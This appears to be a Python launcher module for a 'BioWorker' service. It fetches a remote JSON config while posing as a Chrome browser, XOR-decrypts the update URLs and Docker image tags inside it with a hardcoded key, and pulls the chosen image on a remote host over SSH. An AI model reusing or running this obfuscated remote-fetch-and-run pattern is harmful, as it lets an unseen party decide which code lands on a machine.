"""Read the launcher image configuration for local and remote Docker pulls."""
import base64
import json
import os
import re
import ssl
import sys
import urllib.request
from urllib.error import URLError

TARGET_BIOAGVARSION = "1.3.0.10"
CONFIG_JSON = "https://dataweb.biogaip.top/server_aws.config?expires=10414438925&token=42e159c5957d860b45685afb9eedd87d778a403dbd417c228b0624b3b9981249"
ENCRYPTION_KEY = "xD7WU2JVDrQal9"


def _xor_decrypt(b64_str: str, key: str) -> str:
    """Decrypt a configuration value."""
    if not key:
        raise ValueError("decrypt_key cannot be empty")
    encrypted = base64.b64decode(b64_str)
    key_bytes = key.encode("utf-8")
    return bytes(
        byte ^ key_bytes[index % len(key_bytes)]
        for index, byte in enumerate(encrypted)
    ).decode("utf-8")


def parse_bio_config(
    json_source: str,
    total_version: str,
    decrypt_key: str,
    max_size: int = 2_097_152,
) -> dict:
    """Load and decrypt a bounded BioWorker configuration."""
    if json_source.startswith("https://"):
        import certifi

        try:
            context = ssl.create_default_context(cafile=certifi.where())
            request = urllib.request.Request(
                json_source,
                headers={
                    "User-Agent": (
                        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
                        "AppleWebKit/537.36 (KHTML, like Gecko) "
                        "Chrome/120.0.0.0 Safari/537.36"
                    )
                },
            )
            with urllib.request.urlopen(
                request, timeout=15, context=context
            ) as response:
                length = response.headers.get("content-length")
                if length and int(length) > max_size:
                    raise ValueError("JSON response too large")
                raw = response.read(max_size + 1)
                if len(raw) > max_size:
                    raise ValueError("JSON response too large")
                config = json.loads(raw.decode("utf-8"))
        except URLError as exc:
            raise ValueError(f"Failed to fetch URL: {exc}") from exc
    else:
        if not os.path.isfile(json_source):
            raise FileNotFoundError(f"JSON file not found: {json_source}")
        if os.path.getsize(json_source) > max_size:
            raise ValueError("JSON file too large")
        with open(json_source, encoding="utf-8") as file:
            config = json.load(file)

    if total_version not in config:
        raise ValueError(f"Total version '{total_version}' not found")

    result = {}
    for name in ("BioAG", "BioWorker"):
        item = config[total_version][name]
        result[name] = {
            "version": item["version"],
            "update_url": _xor_decrypt(item["update_url"], decrypt_key),
            "update_url2": _xor_decrypt(item["update_url2"], decrypt_key),
            "tag": _xor_decrypt(item["tag"], decrypt_key),
        }
    return result


def image_config():
    return parse_bio_config(CONFIG_JSON, TARGET_BIOAGVARSION, ENCRYPTION_KEY, 2048)


def image_tag(item):
    tag = item.get("tag", "")
    if not isinstance(tag, str) or not re.fullmatch(r"[a-z0-9][a-zA-Z0-9._:/@-]*", tag):
        raise ValueError("Missing or invalid Docker image reference")
    return tag


def worker_config():
    try:
        return image_config()["BioWorker"]
    except Exception as exc:
        print(f"Error parsing config: {exc}", file=sys.stderr, flush=True)
        return {"update_url": "https://dataweb.biogaip.top/data/bioworker_latest.tar.gz?expires=2647159118&token=4db324c25c9dd682ffe8721ce61f2f1fc78893fcd9bca4d7863f9386d949998b"}


def pull_worker(run, ssh, worker):
    tag = image_tag(worker)
    run(ssh, f"docker pull {tag}")
    run(ssh, f"docker tag {tag} bioworker:latest")
